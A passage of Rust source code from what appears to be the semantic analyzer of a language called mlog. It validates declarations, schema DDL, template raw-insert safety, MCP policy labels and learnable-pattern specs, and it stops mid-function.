/// DDL — a broken schema now fails at `mlog check`, never as an
/// apply-time `SQL_ERROR` surprise (and never as a silent degradation,
/// the №611 references-loss class). No schema declarations → no
/// connection is opened at all (the zero-cost path for every program
/// without schema-as-code).
fn schema_ddl_dryrun(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    let has_schema = declarations
        .iter()
        .any(|d| matches!(d, Declaration::Schema(_)));
    if !has_schema {
        return;
    }
    let conn = match rusqlite::Connection::open_in_memory() {
        Ok(c) => c,
        Err(e) => {
            errors.push(SpannedError::at_line(
                format!(
                    "schema DDL dry-run: cannot open the in-memory SQLite connection: {}",
                    e
                ),
                0,
            ));
            return;
        }
    };
    for decl in declarations {
        if let Declaration::Schema(schema) = decl {
            for table in &schema.tables {
                let ddl = crate::ast::schema_table_ddl(table);
                if let Err(e) = conn.execute_batch(&ddl) {
                    errors.push(SpannedError::at(
                        format!(
                            "schema '{}' — the generated DDL for table '{}' is rejected by SQLite (check dry-run): {} [DDL: {}]",
                            schema.name, table.name, e, ddl
                        ),
                        table.span.clone(),
                    ));
                }
            }
        }
    }
}

// ── №1108 (MX-009, issue #2312, ADR-0239): the cron_add dispatch-target ──
// ── guard — the walker collecting the cron_add registrations from a    ──
// ── pattern body (best-effort over the container statements; the       ──
// ── direct call and the nested-let forms are the pinned cases)         ──

/// The identifier-form predicate for the prompt literal (the same
/// alphabet the language identifiers carry — «a builtin or pattern
/// NAME»).
fn cron_prompt_is_identifier_form(s: &str) -> bool {
    !s.is_empty()
        && s.chars()
            .next()
            .map(|c| c == '_' || c.is_ascii_alphabetic())
            .unwrap_or(false)
        && s.chars().all(|c| c == '_' || c.is_ascii_alphanumeric())
}

/// Collect the `cron_add(expr, prompt)` registrations from an
/// expression: (cron_expr, prompt, in_try). The `try` wrapper marks the
/// declared failure path.
fn collect_cron_add_registrations(
    expr: &Expr,
    in_try: bool,
    found: &mut Vec<(String, String, bool)>,
) {
    match expr {
        Expr::FnCall { name, args, .. } => {
            if name == "cron_add" && args.len() >= 2 {
                if let (
                    Expr::StringLit {
                        value: cron_expr, ..
                    },
                    Expr::StringLit { value: prompt, .. },
                ) = (&args[0], &args[1])
                {
                    found.push((cron_expr.clone(), prompt.clone(), in_try));
                }
            }
            for a in args {
                collect_cron_add_registrations(a, in_try, found);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                collect_cron_add_registrations(a, in_try, found);
            }
        }
        Expr::Try { expr, .. } => collect_cron_add_registrations(expr, true, found),
        Expr::BinaryOp { left, right, .. } => {
            collect_cron_add_registrations(left, in_try, found);
            collect_cron_add_registrations(right, in_try, found);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            collect_cron_add_registrations(condition, in_try, found);
            collect_cron_add_registrations(then_branch, in_try, found);
            collect_cron_add_registrations(else_branch, in_try, found);
        }
        Expr::List { items, .. } => {
            for i in items {
                collect_cron_add_registrations(i, in_try, found);
            }
        }
        Expr::IndexAccess { object, index, .. } => {
            collect_cron_add_registrations(object, in_try, found);
            collect_cron_add_registrations(index, in_try, found);
        }
        Expr::FieldAccess { object, .. } => {
            collect_cron_add_registrations(object, in_try, found);
        }
        Expr::StructLit { fields, .. } => {
            for f in fields.values() {
                collect_cron_add_registrations(f, in_try, found);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            collect_cron_add_registrations(condition, in_try, found);
            for s in then_body {
                collect_cron_add_registrations_stmt(s, in_try, found);
            }
            for (cond, body) in else_ifs {
                collect_cron_add_registrations(cond, in_try, found);
                for s in body {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
            if let Some(eb) = else_body {
                for s in eb {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
        }
        Expr::MatchExpr {
            scrutinee, arms, ..
        } => {
            collect_cron_add_registrations(scrutinee, in_try, found);
            for arm in arms {
                for s in arm.body() {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
        }
        // the leaf variants carry no nested registrations
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. }
        | Expr::HandleSource { .. }
        | Expr::ProvBind { .. } => {}
    }
}

/// The statement-level walker (the pattern/tool body form).
fn collect_cron_add_registrations_stmt(
    stmt: &Statement,
    in_try: bool,
    found: &mut Vec<(String, String, bool)>,
) {
    match stmt {
        Statement::LetBinding { value, .. } => {
            collect_cron_add_registrations(value, in_try, found);
        }
        Statement::Assign { value, .. } => {
            collect_cron_add_registrations(value, in_try, found);
        }
        Statement::Each { iterable, body, .. } => {
            collect_cron_add_registrations(iterable, in_try, found);
            for s in body {
                collect_cron_add_registrations_stmt(s, in_try, found);
            }
        }
        Statement::EachWithIndex { iterable, body, .. } => {
            collect_cron_add_registrations(iterable, in_try, found);
            for s in body {
                collect_cron_add_registrations_stmt(s, in_try, found);
            }
        }
        Statement::While {
            condition, body, ..
        } => {
            collect_cron_add_registrations(condition, in_try, found);
            for s in body {
                collect_cron_add_registrations_stmt(s, in_try, found);
            }
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            collect_cron_add_registrations(condition, in_try, found);
            for s in then_body {
                collect_cron_add_registrations_stmt(s, in_try, found);
            }
            for (cond, body) in else_ifs {
                collect_cron_add_registrations(cond, in_try, found);
                for s in body {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
            if let Some(eb) = else_body {
                for s in eb {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
        }
        Statement::IfThen {
            condition, body, ..
        } => {
            collect_cron_add_registrations(condition, in_try, found);
            for s in body {
                collect_cron_add_registrations_stmt(s, in_try, found);
            }
        }
        Statement::Return { value, .. } => {
            collect_cron_add_registrations(value, in_try, found);
        }
        Statement::ExprStmt { expr, .. } => {
            collect_cron_add_registrations(expr, in_try, found);
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            collect_cron_add_registrations(scrutinee, in_try, found);
            for arm in arms {
                for s in arm.body() {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
            if let Some(eb) = else_body {
                for s in eb {
                    collect_cron_add_registrations_stmt(s, in_try, found);
                }
            }
        }
        Statement::Break | Statement::Continue => {}
        // №266 statements carry their payload exprs inside their decl
        // shapes — the direct cron_add call sites (the pinned class) do
        // not live there in the corpus; the walker extends mechanically
        // if a case appears.
        Statement::Memorize(_) | Statement::Forget(_) | Statement::Relate(_) => {}
    }
}

/// Perform semantic analysis on a list of declarations (without executing them).
/// Validates:
///   - Entity types referenced in records exist
///   - Field initializers reference valid fields
///   - Patterns/learnables invoked in flows exist
///   - Flow branch targets are known patterns
///   - Duplicate entity/pattern/flow names
///   - Rule targets reference existing entities
///   - Adapt/mutate targets reference existing learnable patterns
///   - Relate/sandbox declarations are well-formed
///   - MlogServer middleware names are valid (Phase 6.1)
///   - Route methods are valid HTTP methods (Phase 6.1)
///   - Template return type is Html (Phase 6.2)
///   - Opaque types used in correct contexts (Phase 6.2–6.5)
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn check_program(declarations: &[Declaration]) -> AnalysisResult {
    // №958 (the audit 12.11 M-1): the ENTRY depth guard — the iterative
    // measurement refuses the pathological AST before ANY recursive
    // walker sees it (the walkers are then bounded by construction).
    if let Some((depth, limit)) = crate::depth_guard::declarations_depth_exceeds(declarations) {
        return AnalysisResult {
            errors: vec![SpannedError::at(
                format!(
                    "[INPUT_TOO_DEEP] the expression tree depth {} exceeds the analysis limit {} (METALOGOS_MAX_INPUT_DEPTH, №958) — split the expression or raise the limit",
                    depth, limit
                ),
                Span::unknown(),
            )],
            warnings: Vec::new(),
        };
    }
    // №765 (gh#1418, Wave 59 — the audit S-1b): the raw-position map is
    // seeded here too — the position-aware render arm in expr_label
    // reads it on the CHECK path (the audit entries seed for their own
    // path; re-seeding overwrites — each invocation is self-contained,
    // the seed_render_raw contract).
    crate::html_label::seed_render_raw(declarations);
    // №1034: the pg schema facts ride the same per-invocation contract —
    // the expr_label pg_row_flow_label arm reads them on this path.
    install_pg_schemas(declarations);
    // №950 (ADR-0154 §12.3): the interprocedural summaries are seeded
    // AFTER the raw-position map, because the probe runs below re-enter
    // the sink walk and the render arm reads that map. Re-seeding
    // overwrites — the same self-contained-entry-point contract.
    seed_interproc_summaries(declarations);
    let mut result = AnalysisResult::default();
    let mut entity_types: HashSet<String> = HashSet::new();
    let mut entity_names: HashSet<String> = HashSet::new();
    let mut pattern_names: HashSet<String> = HashSet::new();
    let mut learnable_names: HashSet<String> = HashSet::new();
    let mut flow_names: HashSet<String> = HashSet::new();
    // Наряд №238 (Vision R4.1): vision declaration names (duplicate check).
    let mut vision_names: HashSet<String> = HashSet::new();
    // №947 (ADR-0223, W3 §13.12): spec declaration names (duplicate check).
    let mut spec_names: HashSet<String> = HashSet::new();
    let builtin_names = crate::builtins::builtin_name_set();
    let mut role_names: HashSet<String> = HashSet::new();
    let mut pattern_param_counts: HashSet<(String, usize)> = HashSet::new();
    // №617 (ledger gh#967 §3): entity names carrying a DECLARED opaque
    // type (Html/Query/Secret/Encrypted/Hash/Session) — the static fact
    // for the opaque-concat check. TW seeds ALL entities into
    // `self.variables` before any pattern body runs (execution.rs:77/88),
    // so the map is built over the WHOLE declaration list regardless of
    // source order — same lookup semantics the runtime Ident read has.
    let mut entity_opaque: HashMap<String, String> = HashMap::new();
    // №662 (ADR-0188 option (б), the owner's verdict gh#1123): the
    // template names (the №250 registration set — the same declarations
    // the compiler registers) and the pattern param types (RESOLVED
    // through the №119 alias map) — the two facts the (б) checker rules
    // read: the unknown-template refusal and the argument-position
    // coercion refusal.
    let mut template_names: HashSet<String> = HashSet::new();
    // №685 (gh#1252, В44): template name → the RESOLVED param type names
    // (positional, the render() argument order) — the argument-position
    // coercion rule for render() reads it (the №662 rule-1 twin for
    // templates: a String-shaped argument into an Html-typed parameter is
    // the implicit coercion the runtime accepts silently).
    let mut template_param_types_resolved: HashMap<String, Vec<String>> = HashMap::new();
    let mut pattern_param_types_resolved: HashMap<String, Vec<String>> = HashMap::new();
    // Наряд №181 (ADR-0117): reflex declarations — name → labels set.
    // Used to validate distill_to references and labels-non-empty rule.
    let mut reflex_decls: HashMap<String, Vec<String>> = HashMap::new();

    // Наряд №119: build type alias map and collect errors
    let (type_alias_map, alias_errors) = build_type_alias_map(declarations);
    for e in alias_errors {
        // build_type_alias_map returns Vec<String> (defined in ast.rs,
        // also consumed by interpreter/execution.rs). The errors don't
        // carry a span — `SpannedError::at_line(e, 0)` produces a
        // Span::unknown() which the LSP layer maps to line 0 (the
        // previous hardcoded fallback behavior).
        result.errors.push(SpannedError::at_line(e, 0));
    }
    let alias_names: HashSet<String> = type_alias_map.keys().cloned().collect();

    // Наряд №322 (ADR-0154): validate label annotations everywhere the
    // grammar allows them. This is what makes the annotation "visible to
    // semantics" — the label carrier (`ast::LabelAnn`) is parsed with a
    // span, and unknown words fail here, not silently later.
    for decl in declarations {
        validate_decl_labels(decl, &mut result.errors);
    }

    // №1027 (M1-6b): the let-annotation checks — the words validate and
    // the annotation may only STRENGTHEN the actual label (the
    // weakening is the loud [LABEL_ANNOTATION] error; the corpus
    // without annotations walks untouched).
    for decl in declarations {
        check_let_annotation_labels(decl, &mut result.errors);
    }

    // Наряд №324 (ADR-0154 §9): effect trail in pattern signatures.
    // Validates the trail words (io|audit), computes the factual body
    // effects of every pattern/tool-method/learnable (interprocedural
    // fixpoint over the call graph — converges on recursion), and gates
    // every DECLARED trail: factual ⊑ declared, excess = loud error.
    // Patterns without a declared trail are ungated (zero delta).
    check_effect_trails(declarations, &mut result.errors);

    // №673 (gh#1200, В41): BREAK_OUTSIDE_LOOP — the break/continue edges
    // №658-a (crossing the value channel) and №658-b (outside any loop)
    // were «молча неверные» on the VM (the class-4 dictionary №653): the
    // TW refused at RUNTIME, the VM absorbed the signal (or compiled the
    // statement to nothing). The refusal shifts left to the semantic
    // gate — BEFORE execution, on BOTH backends (compile_program calls
    // the same shared walker). The runtime mirrors stay untouched as
    // backstops.
    result
        .errors
        .extend(break_outside_loop_violations(declarations));

    // №685 (gh#1252, В44): RAW_INSERT_NOT_HTML — the S-1 fail-closed gate:
    // a template parameter used in the raw insert `{{{ param }}}` must be
    // declared Html. The N9 raw form landed the value VERBATIM while every
    // layer answered «sanitized» — the audit's XSS scenario passed
    // check/run/serve silently. The refusal shifts left to the semantic
    // gate — BEFORE execution, on BOTH backends (compile_program calls the
    // same shared walker, the №673 contour shape).
    result
        .errors
        .extend(raw_insert_not_html_violations(declarations));

    // №695 (gh#1274, В46): SAFE_PIPE_NOT_HTML + UNSAFE_PIPE_FORM — the
    // ADR-0188 phase-2 gate: the safe stage `{{ param | safe }}` inserts
    // RAW, so its parameter must be declared Html (the №685 mirror), and
    // every unrecognized pipe form refuses LOUDLY (the N9 refusal
    // shifted left). The refusal is BEFORE execution on BOTH backends
    // (compile_program calls the same shared scan, the №673 contour
    // shape); the registration refusal stays as the runtime backstop.
    result.errors.extend(safe_pipe_violations(declarations));

    // №611 (P0 bugfix): the check-time DDL dry-run for schema-as-code.
    // `mlog check` previously did not validate the generated DDL at all —
    // a schema SQLite rejects (the №611 broken `REFERENCES parent(.)`
    // clause, reserved-word identifiers, …) came back green on check and
    // exploded only at apply time (or was silently degraded — the
    // №611 references loss itself). The dry-run renders each table
    // through the SAME SSOT renderer the interpreter apply uses
    // (ast::schema_table_ddl) and executes it on an in-memory SQLite
    // connection: DDL rejected by SQLite = a check error, never an
    // apply-time surprise.
    schema_ddl_dryrun(declarations, &mut result.errors);

    // Наряд №331 (ADR-0162 §2.5): media handles are opaque — any field
    // access on a media-typed expression is a COMPILE error; bytes are
    // reachable only through the sanctioned materialization sink
    // (media_save, №325-gated).
    check_media_handle_opacity(declarations, &mut result.errors);

    // Наряд №332 (ADR-0164): the origin chain — a media handle without
    // origin is not constructed (§7.4 rule); origin declarations are
    // validated loudly (unknown kinds/fields/labels).
    check_media_origin_chain(declarations, &mut result.errors);

    // Наряд №325 (ADR-0161): validate the compatibility profile shape —
    // unknown profile names / options / egress modes are loud errors
    // (a compat-profile mistake must never be a silent no-op).
    for decl in declarations {
        if let Declaration::Profile(p) = decl {
            if let Err(e) = crate::profile::validate(p) {
                result.errors.push(SpannedError::at(e, p.span.clone()));
            }
        }
    }

    // №801 (gh#1548, the gateway G2): validate the MCP policy — each
    // entry names an UPSTREAM tool (the `upstream.tool` form; a bare
    // name is the local-tool namespace whose policy compiles from the
    // body, №394) and carries a parsable Label annotation (ADR-0154 §3:
    // the conf word required, the integrity defaults trusted). A
    // miscalibrated class must never be a silent no-op — the gateway
    // makes denial decisions FROM these entries.
    for decl in declarations {
        if let Declaration::McpPolicy(p) = decl {
            for entry in &p.entries {
                if !entry.tool.contains('.') {
                    result.errors.push(
                        SpannedError::at(
                            format!(
                                "[MCP_POLICY] tool '{}' must be the UPSTREAM form `upstream.tool` — a bare name is the local-tool namespace (its policy compiles from the body, №394)",
                                entry.tool
                            ),
                            entry.span.clone(),
                        )
                        .with_kind(SemanticErrorKind::McpPolicyInvalid),
                    );
                }
                if let Err(e) = crate::labels::Label::parse(&entry.label) {
                    result.errors.push(
                        SpannedError::at(
                            format!(
                                "[MCP_POLICY] tool '{}': unknown label word '{}' — the label is a Label annotation (the conf word required: public|consented|private|poisoned; the integrity: trusted|untrusted; e.g. \"public, untrusted\")",
                                entry.tool, e.word
                            ),
                            entry.span.clone(),
                        )
                        .with_kind(SemanticErrorKind::McpPolicyInvalid),
                    );
                }
            }
        }
    }

    // Наряд №336 (ADR-0165 §2.4): the BackendSelect ladder companion
    // check — statically-visible ladders are verified against the №333
    // registry SSOT (unknown rung / class mismatch / duplicates), and a
    // `device { mode: production }` profile refuses unverifiable
    // (PendingNo334) rungs at BUILD time.
    check_backend_select_ladders(declarations, &mut result.errors);

    // №839 (ADR-0202 §2.3, wave 71 — W-A): the license-class × profile
    // permit rule — a statically-visible backend selection (a literal
    // ladder rung, a `vision` model field) whose license class the
    // program's profile does not permit is a LOUD refusal before run
    // (the dedicated `LICENSE_CLASS_NOT_ALLOWED` code; the permit
    // predicate is shared with the №333 audit gate).
    for v in license_class_violations(declarations) {
        result.errors.push(SpannedError::at(v.message, v.span));
    }

    // Наряд №392: deny-event handlers — class validation, handler scope
    // of deny_event()/deny_reason(), exhaustive matching over the deny
    // reasons. Messages carry the [DENY_ prefix the run path blocks on.
    check_deny_events(declarations, &mut result.errors);

    // №1038 (ADR-0232 §2.4): the SAFETY_DOUBLES_REQUIRED invariant —
    // classify-derived egress through the respond family / ws_send /
    // ws_broadcast must be the safety_review wrap. Fires on `mlog check`
    // and blocks the run gates on BOTH backends (the shared pass).
    check_safety_doubles(declarations, &mut result.errors);

    // №802 (gh#1549, волна 65, the C6 R-b 2 static check — the ADR-0198
    // queue): the try result and the `T|Unit` union are verified before
    // use. The refusal fires on `mlog check` and blocks the №523 run
    // gate and the serve/mcp-serve startup gates on BOTH backends (the
    // shared semantic pass); the suppression comment
    // `// allow(unchecked_result|unchecked_option): <reason>` is
    // honored by the source-level callers that hold the file text.
    check_unchecked_uses(declarations, &mut result.errors);

    // №581 (the audit d63cc1d X-1) → №584 (X-1 step 2) → №600 (the audit
    // 25b375e Y-1, release-block): the respond-terminality walk. The
    // early-answer surface keeps the style ADVISORY (a bare respond*
    // outside the route's tail chain → WARNING, the recommended form is
    // `return respond(...)`; the route-body compiler lowers it to
    // Call+Return — exact TW parity). The ONE form the lowering does not
    // reach — a bare respond* nested under a top-level block-form if/else
    // branch, discarded by the serve lane on BOTH backends — is a
    // BLOCKING RESPOND_SWALLOWED error again (fail-closed; №584 had
    // retired the №581 error for ALL forms at once, including this
    // non-working one — the audit's guard-bypass regression).
    check_respond_terminality(declarations, &mut result.warnings, &mut result.errors);

    // First pass: collect all declarations (names)
    for decl in declarations {
        match decl {
            Declaration::EntityType(e) => {
                if !entity_types.insert(e.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate entity type: {}", e.name),
                    ));
                }
            }
            Declaration::EntityRecord(e) => {
                if !entity_names.insert(e.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate entity: {}", e.name),
                    ));
                }
            }
            Declaration::EntitySimple(e) => {
                if !entity_names.insert(e.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate entity: {}", e.name),
                    ));
                }
                // №617: the declared opaque-type fact (resolved through the
                // №119 alias map, the same resolution the runtime coercion
                // applies at execution.rs:85-89).
                let resolved = type_alias_map
                    .get(&e.type_name)
                    .map(|s| s.as_str())
                    .unwrap_or(&e.type_name);
                if crate::ast::is_opaque_type(resolved) {
                    entity_opaque.insert(e.name.clone(), resolved.to_string());
                    // №662 (ADR-0188 option (б), rule 1, the ASSIGNMENT
                    // position): a String-shaped initializer flowing into an
                    // opaque-typed entity is the IMPLICIT coercion the
                    // runtime accepted silently (№114) — the injection
                    // shape reaches the page. The explicit path (an Html
                    // producer — render()) stays legal; the runtime keeps
                    // the backstop for the conditionally-bound cases.
                    if expr_is_string_shaped(&e.value) {
                        result.errors.push(
                            SpannedError::at(
                                format!(
                                    "implicit String→{} coercion in the initializer of entity '{}' — build the value with an explicit {} producer (render)",
                                    resolved, e.name, resolved
                                ),
                                e.span.clone(),
                            )
                            .with_kind(SemanticErrorKind::ImplicitOpaqueCoercion),
                        );
                    }
                }
            }
            Declaration::Pattern(p) => {
                if !pattern_names.insert(p.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate pattern: {}", p.name),
                    ));
                }
                pattern_param_counts.insert((p.name.clone(), p.params.len()));
                // №662: the param types RESOLVED through the alias map —
                // the argument-position coercion rule reads them.
                pattern_param_types_resolved.insert(
                    p.name.clone(),
                    p.params
                        .iter()
                        .map(|pp| {
                            type_alias_map
                                .get(&pp.type_name)
                                .cloned()
                                .unwrap_or_else(|| pp.type_name.clone())
                        })
                        .collect(),
                );
            }
            Declaration::LearnablePattern(lp) => {
                if !learnable_names.insert(lp.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate learnable pattern: {}", lp.name),
                    ));
                }
                pattern_param_counts.insert((lp.name.clone(), lp.params.len()));
            }
            // Наряд №181: collect reflex declarations for cross-reference check.
            Declaration::Reflex(r) => {
                if reflex_decls
                    .insert(r.name.clone(), r.labels.clone())
                    .is_some()
                {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate reflex declaration: {}", r.name),
                    ));
                }
            }
            Declaration::Flow(f) => {
                if !flow_names.insert(f.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate flow: {}", f.name),
                    ));
                }
            }
            // Наряд №238 (Vision R4.1): duplicate vision declaration names
            // are a semantic error (same лекал as reflex/pattern/flow).
            Declaration::Vision(v) => {
                if !vision_names.insert(v.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate vision declaration: {}", v.name),
                    ));
                }
            }
            // №947 (ADR-0223, W3 §13.12): duplicate spec declaration names
            // are a semantic error (ADR-0223 §2.2 guard 1 — the
            // reflex/vision duplicate-name precedent).
            Declaration::Spec(sp) => {
                if !spec_names.insert(sp.name.clone()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("duplicate spec declaration: {}", sp.name),
                    ));
                }
            }
            Declaration::Template(t) => {
                // №662: the template name collected — the №250 registration
                // set (the unknown-template refusal reads it). NOTE: the
                // DUPLICATE-template refusal is NOT added here — the
                // runtime registration is overwrite-idempotent (the №250
                // comment) and a duplicate error would be an unmandated
                // behavior change beyond the (б) letter.
                template_names.insert(t.name.clone());
                // №685: the positional param types (alias-resolved — the
                // same resolution pattern_param_types gets) — the render()
                // argument-position coercion rule reads it.
                template_param_types_resolved.insert(
                    t.name.clone(),
                    t.params
                        .iter()
                        .map(|p| {
                            type_alias_map
                                .get(&p.type_name)
                                .cloned()
                                .unwrap_or_else(|| p.type_name.clone())
                        })
                        .collect(),
                );
                // Templates are also callable as render targets
                pattern_names.insert(t.name.clone());
                if is_opaque_type(&t.return_type) && t.return_type != "Html" {
                    result.errors.push(with_line_prefix(decl, format!(
                        "template '{}' returns opaque type '{}' — only Html is supported as template return type",
                        t.name, t.return_type
                    )));
                }
            }
            _ => {}
        }
    }

    // Second pass: cross-reference validation
    for decl in declarations {
        match decl {
            // Наряд №181 (ADR-0117) Block 2: validate distill_to reference.
            // `distill_to: X` requires:
            //   1. X is declared as `reflex X { ... }` in the same scope
            //   2. If the pattern returns String, the reflex must have a
            //      non-empty `labels` list (closed-label enforcement —
            //      ADR-0117 §3 explicitly excludes free-form generation).
            Declaration::LearnablePattern(lp) => {
                if let Some(distill_target) = &lp.distill_to {
                    match reflex_decls.get(distill_target) {
                        None => {
                            result.errors.push(with_line_prefix(
                                decl,
                                format!(
                                    "learnable pattern '{}': distill_to references '{}' \
                                     which is not declared as `reflex {} {{ ... }}`",
                                    lp.name, distill_target, distill_target
                                ),
                            ));
                        }
                        Some(labels) => {
                            // ADR-0117 §3 enforcement: String-returning patterns
                            // distilling to a reflex with empty labels is rejected
                            // (free-form generation is permanently out of scope).
                            if lp.return_type == "String" && labels.is_empty() {
                                result.errors.push(with_line_prefix(
                                    decl,
                                    format!(
                                        "learnable pattern '{}': distill_to '{}' has empty labels list. \
                                         Free-form text distillation is out of scope (ADR-0117 §3) — \
                                         reflex must declare a closed label set: \
                                         `reflex {} {{ labels: [\"a\", \"b\", ...] ... }}`",
                                        lp.name, distill_target, distill_target
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
            Declaration::EntityRecord(e) => {
                if !entity_types.contains(&e.type_name) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!(
                            "entity '{}' references unknown type '{}'",
                            e.name, e.type_name
                        ),
                    ));
                }
                if let Some(fields) = get_type_fields(declarations, &e.type_name) {
                    for init in &e.fields {
                        if !fields.contains(&init.name.as_str()) {
                            result.errors.push(with_line_prefix(
                                decl,
                                format!(
                                    "entity '{}' initializes unknown field '{}' on type '{}'",
                                    e.name, init.name, e.type_name
                                ),
                            ));
                        }
                    }
                }
            }
            Declaration::EntitySimple(e) => {
                let known_primitives = [
                    "String",
                    "Float",
                    "Bool",
                    "Html",
                    "Query",
                    "Secret",
                    "Encrypted",
                    "Hash",
                    "Session",
                ];
                // Наряд №119: resolve type alias before checking
                let resolved = type_alias_map
                    .get(&e.type_name)
                    .map(|s| s.as_str())
                    .unwrap_or(&e.type_name);
                if !known_primitives.contains(&resolved)
                    && !entity_types.contains(resolved)
                    && !alias_names.contains(&e.type_name)
                {
                    result.warnings.push(with_line_prefix(
                        decl,
                        format!(
                            "entity '{}' uses undeclared type '{}' (may be a forward reference)",
                            e.name, e.type_name
                        ),
                    ));
                }
            }
            Declaration::Rule(r) => {
                if let Expr::Ident { name, .. } = &r.target {
                    if !entity_names.contains(name) {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!("rule target '{}' references undefined entity", name),
                        ));
                    }
                }
            }
            Declaration::Adapt(a) => {
                if !learnable_names.contains(&a.pattern_name) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("adapt: learnable pattern '{}' not found", a.pattern_name),
                    ));
                }
            }
            // №947 (ADR-0223, W3 §13.12): the spec guards — each names the
            // field in the refusal text (ADR-0223 §2.2). The pattern
            // reference must resolve to a LEARNABLE pattern (the machine
            // the spec feeds — the mutate/adapt/eval sibling set); the
            // fallback_if LHS is pinned to `confidence` (the
            // AttestSpecInput machine truth: the record stores
            // (operator_word, value), the runtime fallback gate is
            // confidence-based — learnable.rs «fallback_if: confidence OP
            // threshold → call LLM if condition is TRUE»); the thresholds
            // stay finite (the defensive invariant pin — FLOAT_LITERAL is
            // digit-only today, ADR-0223 §2.2 guard 4).
            Declaration::Spec(sp) => {
                if let Some(p) = &sp.pattern_name {
                    if !learnable_names.contains(p) {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!("spec '{}': learnable pattern '{}' not found", sp.name, p),
                        ));
                    }
                }
                if let Some((metric, op, v)) = &sp.fallback_if {
                    let _ = op;
                    // ADR-0223 §2.2 guard 3: the LHS must be `confidence` —
                    // the one metric the attested fallback gate carries. A
                    // non-confidence metric would alias to the same
                    // (operator_word, value) record and forge a hash across
                    // different declared intents (the §3 rejected
                    // alternative's reason).
                    if metric != "confidence" {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "spec '{}': fallback_if metric '{}' is not the runtime fallback metric — the attested fallback gate is confidence-based (AttestSpecInput: `confidence OP value`); use fallback_if: confidence <op> <value>",
                                sp.name, metric
                            ),
                        ));
                    }
                    if !v.is_finite() {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "spec '{}': field 'fallback_if' threshold is not finite (NaN/inf) — refusing loudly (ADR-0223 §2.2 guard 4)",
                                sp.name
                            ),
                        ));
                    }
                }
                for (field, v) in [("min_accuracy", sp.min_accuracy), ("margin", sp.margin)] {
                    if let Some(v) = v {
                        if !v.is_finite() {
                            result.errors.push(with_line_prefix(
                                decl,
                                format!(
                                    "spec '{}': field '{}' is not finite (NaN/inf) — refusing loudly (ADR-0223 §2.2 guard 4)",
                                    sp.name, field
                                ),
                            ));
                        }
                    }
                }
            }
            Declaration::Mutate(m) => {
                if !learnable_names.contains(&m.pattern_name) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("mutate: learnable pattern '{}' not found", m.pattern_name),
                    ));
                }
                // №826 (ADR-0216): the `rollback_if` metric NAME must be
                // registered — a LOUD refusal at the check, never a silent
                // fallback (the reflex_train convention,
                // `builtins/reflex.rs`). `accuracy` is registered, so the
                // old literal form passes unchanged.
                if let Some(metric) = &m.rollback_metric {
                    if crate::nn::find_metric(metric).is_none() {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "mutate: unknown metric '{}'. Registered metrics: {}",
                                metric,
                                crate::nn::metric_names().join(", ")
                            ),
                        ));
                    }
                }
            }
            Declaration::Eval(e) => {
                if !learnable_names.contains(&e.pattern_name) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("eval: learnable pattern '{}' not found", e.pattern_name),
                    ));
                }
                if e.dataset.is_empty() {
                    result.warnings.push(with_line_prefix(
                        decl,
                        format!(
                            "eval '{}': dataset is empty — eval will trivially pass",
                            e.pattern_name
                        ),
                    ));
                }
            }
            Declaration::Shadow(s) => {
                // №1120 (Shadow G6, the owner's directive verbatim):
                // `production` PARSES but refuses loudly with the
                // LIM-RSI-6 limit code until RSI-3 — the honest
                // production shadow contour is NOT in RSI-1. The
                // refusal lives at the shared semantic check, so both
                // lanes see the SAME bytes by construction. sim_env /
                // battery pass — they are the real deterministic
                // measurements (the DR-1 posture; ADR-0112 untouched —
                // a mock run stays a mock, it is simply not a word
                // here).
                if s.source == crate::ast::ShadowSource::Production {
                    result.errors.push(with_line_prefix(
                        decl,
                        "[LIM-RSI-6] shadow source 'production' refuses loudly until RSI-3 — the typed shadow of RSI-1 measures sim_env | battery only (№1120, G6); the honest production contour opens in RSI-3".to_string(),
                    ));
                }
            }
            Declaration::Gate(g) => {
                // №1126 (plan RSI §4.1): THE SECURITY PIN — the field is
                // REQUIRED and pinned to the literal `audit_pass`.
                // Removing it or substituting the word is impossible:
                // the implicit mandatory gate rides the full check +
                // the №1123/№1124 ratchet on the dispatch.
                match g.security.as_deref() {
                    None => {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
